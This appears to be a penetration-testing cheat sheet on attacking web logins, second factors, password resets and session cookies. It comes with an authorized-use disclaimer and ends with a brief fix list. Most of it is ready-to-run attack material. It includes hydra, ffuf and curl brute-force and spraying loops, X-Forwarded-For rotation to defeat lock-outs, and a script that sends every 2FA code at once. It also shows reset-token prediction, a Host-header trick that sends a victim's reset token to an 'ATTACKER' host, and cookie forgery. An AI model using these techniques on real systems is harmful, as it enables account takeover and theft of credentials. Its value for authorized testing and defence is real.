---
title: Authentication and sessions — Reference
brand: Auth<span>entication</span>
tagline: Authentication reference · by what the login gives away
sub: Every login is a question. Listen to how it says no
---
A practical reference for attacking **logins, second factors, password resets and session
cookies**. It is organised by what you see on the way in. Use only on systems you are
authorized to test, and mind account lock-outs: on a real engagement, agree the limits first.

# Workflow

```
1. What is it? A product with a name has default credentials and known bugs.
2. Is there a way in that needs no password? Registration, forgotten password, a second door.
3. Which users exist? Messages, status codes, sizes, timing.
4. A password: defaults, the user's name, the season and the year, a short list. Then a long one.
5. Slowed down or locked out? Find out what is being counted.
6. A second step? Skip it before guessing it.
7. Forgotten password: read your own reset from end to end before touching anyone else's.
8. Inside: what is the session made of, and does it die when it should?
```

```
B='http://TARGET'
try() { curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' "$B/login" -d "username=$1&password=$2"; }
try admin wrong; try zzznobody wrong
```

# Cheap things first {#cheap-things-first}

```
admin:admin   admin:password   admin:changeme   root:root   root:toor   guest:guest   test:test
the vendor's manual, the quick start guide, the installer's notes, the product's GitHub README
```

Look the product up before guessing: "PRODUCT default password", the documentation, a
default-credentials list (SecLists `Passwords/Default-Credentials`, `cirt.net/passwords`).
Appliances are installed once and rarely revisited.

# Which users exist {#which-users-exist}

One request with a user that cannot exist, one with a user that probably does, and compare
everything.

| What differs | Example |
|---|---|
| The message | "No such user" against "Wrong password" |
| The status code or the redirect | 200 against 302, `/login?e=1` against `/login?e=2` |
| The size | one byte is enough |
| The time | a real user's password is checked against a slow hash: tens of milliseconds more |
| Another form | registration ("that username is taken"), forgotten password ("no account with that email") |
| A lock-out | only real accounts get locked |

```
for u in $(cat names.txt); do
  printf '%-14s %s\n' "$u" "$(curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}' "$B/login" -d "username=$u&password=x")"
done | sort -k4 -n
```

For timing, repeat each name three or more times and compare medians, and send a long password
(a hundred characters) to make the hash work harder. Candidate names: the team page, email
addresses (`first.last`, `flast`, `first`), commit authors, document metadata.

```
ffuf -u "$B/login" -d 'username=FUZZ&password=x' -w names.txt -H 'Content-Type: application/x-www-form-urlencoded' -mr 'not the password'
hydra -L names.txt -p x TARGET http-post-form '/login:username=^USER^&password=^PASS^:F=no rota account'
```

# The password

```
for p in $(cat passwords.txt); do
  curl -s -o /dev/null -w "%{http_code} $p\n" "$B/login" -d "username=gideon&password=$p"
done | grep -v '^401'
```

```
ffuf -u "$B/login" -d 'username=gideon&password=FUZZ' -w passwords.txt -H 'Content-Type: application/x-www-form-urlencoded' -fc 401
hydra -l gideon -P passwords.txt -s 8220 127.0.0.1 http-post-form '/door/rota/login:username=^USER^&password=^PASS^:F=not the password'
```

Order of lists: the user's own name and the company's, `Season+Year` (`Winter2026`,
`Summer2026!`), the top hundred, then rockyou. With many users and a lock-out, **spray**: one
password against every user, then wait.

# Being slowed down {#being-slowed-down}

Find out what is counted before trying to get round it. Lock yourself out and change one thing
at a time.

| It counts by | Get round it with |
|---|---|
| Address, read from a header | `X-Forwarded-For`, `X-Real-IP`, `Client-IP`, `True-Client-IP`: a new value per attempt |
| Session cookie | Drop the cookies between attempts |
| Username, compared exactly | `Admin`, `admin ` (with a space), `admin%00` |
| The path | `/login/`, `/LOGIN`, `/login?x=1`, an older API (`/api/v1/login`) |
| Wrong attempts in a row | A correct login of your own account every two attempts resets the counter |
| One password per request | A list in JSON: `{"password": ["a", "b", "c"]}` |

```
n=0; for p in $(cat passwords.txt); do n=$((n+1))
  curl -s -o /dev/null -w "%{http_code} $p\n" -H "X-Forwarded-For: 10.0.$((n/250)).$((n%250))" "$B/login" -d "username=sommelier&password=$p"
done | grep -v '^401'
```

If the error message shows the address it counted, you can see at once whether your header was
believed.

# The second step {#the-second-step}

Skip it before you guess it.

```
1. Sign in with the password. You now hold a cookie.
2. Ask for the pages behind the login with that cookie, without doing the second step.
```

| Works | Why |
|---|---|
| Asking for `/dashboard` directly | The session was complete after the password |
| No code, an empty code, `null` | The code is only checked when it is there |
| `true` in JSON | A loose comparison |
| A list of codes | The server looks for the right one in the list: send them all |
| Every code from 0000 to 9999 | Nothing counts the attempts |
| Somebody else's username in the second step | The code is checked against your account, the login completed for theirs |

```
python3 -c "import json;print(json.dumps({'code':['%04d'%n for n in range(10000)]}))" > codes.json
curl -s -b 'session=COOKIE' -H 'Content-Type: application/json' -d @codes.json "$B/2fa" -i | head -5

seq -w 0 9999 | ffuf -u "$B/2fa" -b 'session=COOKIE' -d 'code=FUZZ' -w - -H 'Content-Type: application/x-www-form-urlencoded' -fc 401
```

A form with a field called `code[]` is telling you that the server takes a list.

# Forgotten passwords {#forgotten-passwords}

Do your own reset first and read all of it: the answer, the email, the link, the token, every
field of every step.

| The token | Do |
|---|---|
| Comes back in the answer | Ask for the victim's and read it |
| 4 to 6 digits | Try them all |
| 32, 40 or 64 hex characters | A hash of what? Your name, your email, the time, a counter |
| Decodes from base64 or hex | Change what is inside |
| Changes every second and nothing else | It is made from the clock: compute it for the second you asked |
| Long, random, different every time | Leave it and attack what is around it |

```
date +%s; curl -si "$B/forgot" -d 'username=victim' | grep -i '^date'
for t in $(seq $((S-3)) $((S+3))); do
  k=$(printf %s "victim$t" | md5sum | cut -d' ' -f1)
  printf '%s %s\n' "$(curl -s -o /dev/null -w '%{http_code}' "$B/reset?token=$k")" "$k"
done
```

Around a good token:

| Weakness | How |
|---|---|
| The link is built from the request | `X-Forwarded-Host: ATTACKER`, or a second `Host` header. The victim's email then points at you, token included. A mail scanner or the victim opens it. |
| The last step says whose password it is | Go through the steps as yourself, change the `username` (or `email`, or `id`) field on the last one |
| The token is not tied to the account | Use your token with their username |
| The token never dies | An old email, a referer, a log |
| The email field takes two addresses | `email=victim@x&email=me@y`, `email=victim@x,me@y`, a JSON list |
| A security question | Public answers: the team page, social networks. Or register your own and see whether the answer check is tied to the account at all |

# The cookie {#the-cookie}

```
1. Sign in twice and compare. Does anything stay the same?
2. Decode every part: base64, hex, URL-encoding. Split on . : | -
3. 32 hex characters is an MD5: of your username? your id? your username and something public?
```

```
printf %s 'YOURNAME' | md5sum;  printf %s 'YOURNAME:2026-12-28' | md5sum;  printf %s 'YOURPASSWORD' | md5sum
```

| The cookie is | Forge |
|---|---|
| `base64(user)` or `user=admin` | Write the other name |
| `base64(user:md5(password))` | Crack the MD5, or brute-force the cookie instead of the login |
| `user.md5(user + something public)` | Compute it for the victim |
| Signed with a secret (`eyJ...`, `s:...`) | See the JWT reference, or look for the secret |

Sessions: is the cookie the same before and after signing in (fixation)? Does it still work
after signing out, after a password change, after a week?

# Reporting and fixing

- One message, one status and one delay for every failed login, and the hash always computed.
- Count failures per account **and** per address, and take the address from the connection.
- The session becomes valid only when every step has passed, and the server remembers which
  account the steps were for. Nothing the client sends says whose password is being changed.
- Reset tokens: random, single use, short lived, bound to the account, and the link built from
  a configured address, never from the request.
- Remember-me cookies: a random value stored on the server, nothing computed from the user.
